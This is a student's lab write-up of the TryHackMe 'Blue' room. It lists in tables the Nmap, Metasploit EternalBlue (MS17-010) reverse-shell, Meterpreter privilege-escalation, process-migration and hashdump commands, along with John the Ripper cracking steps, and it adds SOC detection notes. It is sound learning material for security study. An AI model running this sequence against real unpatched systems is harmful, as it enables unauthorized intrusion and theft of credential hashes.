# TryHackMe – Blue

## Lab Completion Proof

![Lab Completion Screenshot](screenshot/room-completed.png)

*Screenshot showing successful completion of the Blue room.*

## Overview

In this room, I learned how to identify and exploit a vulnerability in a Windows machine using Nmap and Metasploit.

The main focus of this lab was the **EternalBlue vulnerability (MS17-010)**, which affects the SMB service in vulnerable Windows systems.

I practiced scanning the target, identifying the vulnerability, gaining access using Metasploit, escalating privileges, converting a normal shell into a Meterpreter session, and cracking password hashes.

## What I Learned

### 1. Reconnaissance

Reconnaissance is the first step in a penetration testing process. It involves collecting information about the target system before attempting exploitation.

In this task, I used Nmap to scan the target machine and identify open ports, running services, and possible vulnerabilities.

**Important concepts:**

- Port scanning helps identify open ports on a target machine.
- Service identification helps determine which services are running.
- Version detection helps identify the software and service versions.
- Vulnerability identification helps determine whether a service has known security weaknesses.

**Important Nmap commands:**

| Command | Description |
|---|---|
| `nmap TARGET_IP` | Performs a basic scan of the target. |
| `nmap -sV TARGET_IP` | Detects service versions. |
| `nmap -sC TARGET_IP` | Runs default Nmap scripts. |
| `nmap -p- TARGET_IP` | Scans all TCP ports. |
| `nmap -Pn TARGET_IP` | Skips host discovery and treats the target as online. |

**What I understood:**

- Nmap helps identify the services exposed by a target system.
- Open ports can provide information about the applications running on the machine.
- The SMB service was important in this lab because it was affected by the EternalBlue vulnerability.
- The target did not respond to normal ICMP ping requests, so host discovery needed to be handled accordingly.

### 2. Understanding EternalBlue (MS17-010)

EternalBlue is an exploit associated with the **MS17-010 security vulnerability** in Microsoft's SMBv1 implementation.

SMB stands for Server Message Block. It is a network protocol used for sharing files, printers, and other resources between systems.

**Important points I learned:**

- MS17-010 is a Microsoft security bulletin covering multiple SMB vulnerabilities.
- EternalBlue is commonly associated with CVE-2017-0144.
- The vulnerability affects vulnerable implementations of SMBv1.
- Attackers can exploit vulnerable systems to execute code remotely.
- Successful exploitation can allow an attacker to gain unauthorized access to a target machine.

**What I understood:**

- SMB is commonly used for file and resource sharing in Windows networks.
- A vulnerable SMB service can create a serious security risk.
- Keeping Windows systems updated helps protect against known vulnerabilities.
- Disabling SMBv1 where it is not required reduces the attack surface.

### 3. Gaining Access Using Metasploit

After identifying the vulnerability, I learned how to use Metasploit to exploit the target machine.

Metasploit provides an exploit module for EternalBlue that can be used against vulnerable Windows systems.

**Important commands and concepts:**

| Command / Concept | Description |
|---|---|
| `msfconsole` | Starts the Metasploit console. |
| `search ms17_010` | Searches for modules related to MS17-010. |
| `use exploit/windows/smb/ms17_010_eternalblue` | Selects the EternalBlue exploit module. |
| `show options` | Displays the required module options. |
| `set RHOSTS TARGET_IP` | Sets the target IP address. |
| `set payload windows/x64/shell/reverse_tcp` | Selects a Windows 64-bit reverse TCP shell payload. |
| `exploit` | Executes the selected exploit. |

**What I understood:**

- An exploit module targets a particular vulnerability.
- `RHOSTS` specifies the target machine.
- A reverse TCP payload attempts to establish a connection back to the attacking machine.
- After successful exploitation, I received a command shell on the target system.
- This demonstrated how an attacker could gain remote access by exploiting an unpatched SMB vulnerability.

### 4. Privilege Escalation and Shell Conversion

After gaining initial access, I learned how to convert a normal command shell into a Meterpreter session.

Meterpreter provides additional commands and functionality compared to a basic command shell.

**Important commands and concepts:**

| Command / Concept | Description |
|---|---|
| `CTRL + Z` | Backgrounds the current shell session. |
| `sessions` | Lists active sessions. |
| `use post/multi/manage/shell_to_meterpreter` | Selects the post-exploitation module used to convert a shell into Meterpreter. |
| `show options` | Displays the module options. |
| `set SESSION 1` | Specifies the session to convert. |
| `run` | Executes the selected post module. |
| `sessions -i 1` | Interacts with the selected session. |
| `getsystem` | Attempts to elevate privileges on the target. |
| `getuid` | Displays the current user account. |
| `shell` | Opens a normal command shell. |
| `whoami` | Displays the current Windows user. |

**What I understood:**

- A normal shell provides basic command-line access.
- Meterpreter provides additional post-exploitation capabilities.
- The `shell_to_meterpreter` module helps upgrade an existing shell.
- `getsystem` attempts to obtain SYSTEM-level privileges.
- `NT AUTHORITY\SYSTEM` is a highly privileged Windows account.
- Privilege escalation allows an attacker to gain permissions beyond their initial access.

### 5. Process Identification and Migration

I learned how to identify running processes and migrate a Meterpreter session into another process.

Process migration can help an attacker move Meterpreter into a different running process.

**Important commands:**

| Command | Description |
|---|---|
| `ps` | Lists running processes on the target. |
| `getpid` | Displays the current process ID. |
| `getuid` | Displays the current user account. |
| `migrate PROCESS_ID` | Attempts to move Meterpreter into another process. |

**What I understood:**

- Every running process has a unique Process ID (PID).
- The `ps` command helps identify processes and their associated information.
- A process may run under a particular user account.
- Process migration moves Meterpreter from one process to another.
- The selected process should have suitable privileges and architecture compatibility.

In this lab, I learned that having SYSTEM privileges does not automatically mean the current Meterpreter process is running inside a SYSTEM-owned process.

### 6. Password Hash Dumping and Cracking

After obtaining elevated privileges, I learned how to retrieve Windows password hashes and attempt to crack them.

Windows stores local account information and password-related data in the Security Accounts Manager (SAM) database.

**Important commands and concepts:**

| Command / Concept | Description |
|---|---|
| `hashdump` | Attempts to retrieve Windows SAM password hashes. |
| `getuid` | Checks the current user privileges. |
| `John the Ripper` | A password security auditing and password-cracking tool. |
| `john HASH_FILE` | Attempts to crack hashes using John the Ripper's default approach. |
| `john --show HASH_FILE` | Displays passwords successfully recovered by John. |

**What I understood:**

- Windows stores local account password hashes in the SAM database.
- A password hash is a one-way representation of a password.
- `hashdump` attempts to retrieve password hashes from the target.
- John the Ripper can test password guesses against supported hash formats.
- Password cracking helps demonstrate the risk of weak passwords.
- A retrieved hash does not directly reveal the original plaintext password.

### 7. Finding Flags

In the final task, I learned how to explore important Windows directories and locate three flags placed on the target machine.

The flags represented important locations within the Windows system.

**The three flag locations were based on these hints:**

1. **System Root:** The first flag was located in the root directory of the Windows system.
2. **Password Storage Location:** The second flag was located in the area associated with Windows password storage.
3. **Administrator's Files:** The third flag was located in a directory where administrators commonly store personal or useful files.

**What I understood:**

- Windows has important system directories that store operating system files and account-related information.
- The SAM database is associated with local Windows account information.
- Administrator directories may contain sensitive files and information.
- Understanding the Windows filesystem helps during security investigations and incident response.

## Practical Experience

During this room, I practiced different stages of a penetration testing process in the TryHackMe lab environment.

- Scanned a Windows target using Nmap.
- Identified open ports and running services.
- Investigated the MS17-010 EternalBlue vulnerability.
- Used Metasploit to select and configure the EternalBlue exploit.
- Gained initial access through a reverse TCP shell.
- Converted the normal shell into a Meterpreter session.
- Obtained SYSTEM-level privileges.
- Identified running processes and practiced process migration.
- Retrieved Windows password hashes using `hashdump`.
- Learned how to crack password hashes using John the Ripper.
- Explored important Windows directories and located the three flags.

## SOC Analyst Relevance

Understanding the Blue room is useful for a SOC Analyst because it demonstrates how attackers can exploit vulnerable Windows systems and what activities may occur after gaining access.

- **Network Reconnaissance:** Helps identify suspicious port scanning and service discovery activities.
- **SMB Monitoring:** Helps investigate unusual SMB traffic and potential exploitation attempts.
- **Vulnerability Management:** Helps understand the importance of identifying and patching MS17-010 vulnerabilities.
- **Exploit Detection:** Helps recognize attempts to exploit vulnerable Windows systems.
- **Reverse Shell Detection:** Helps investigate unexpected outbound connections from internal systems.
- **Privilege Escalation:** Helps identify suspicious attempts to obtain SYSTEM-level privileges.
- **Process Monitoring:** Helps detect unusual process creation, execution, and migration activities.
- **Credential Access:** Helps investigate attempts to access SAM database contents and password hashes.
- **Password Security:** Helps understand the risks of weak passwords and the importance of strong authentication.

A SOC Analyst should monitor Windows security events, process activity, network connections, and suspicious SMB traffic to identify possible exploitation and post-exploitation behaviour.

## Key Takeaways

- Nmap is useful for discovering open ports and identifying running services.
- EternalBlue is associated with the MS17-010 SMB vulnerability.
- Metasploit can be used to exploit vulnerable Windows systems.
- A reverse shell provides remote command-line access to a target.
- Meterpreter provides additional post-exploitation capabilities.
- Privilege escalation can allow an attacker to obtain SYSTEM-level access.
- Process migration moves Meterpreter into another running process.
- The SAM database stores local Windows account information and password hashes.
- John the Ripper can be used to test and crack password hashes.
- Keeping Windows systems updated and disabling unnecessary SMBv1 support helps reduce security risks.

## Lab Details

- **Platform:** TryHackMe
- **Learning Path:** Cyber Security 101
- **Room:** Blue
- **Status:** Completed
- **Room Link:** https://tryhackme.com/room/blue

## Disclaimer

These notes document my learning from an authorized TryHackMe lab environment and are intended for educational purposes.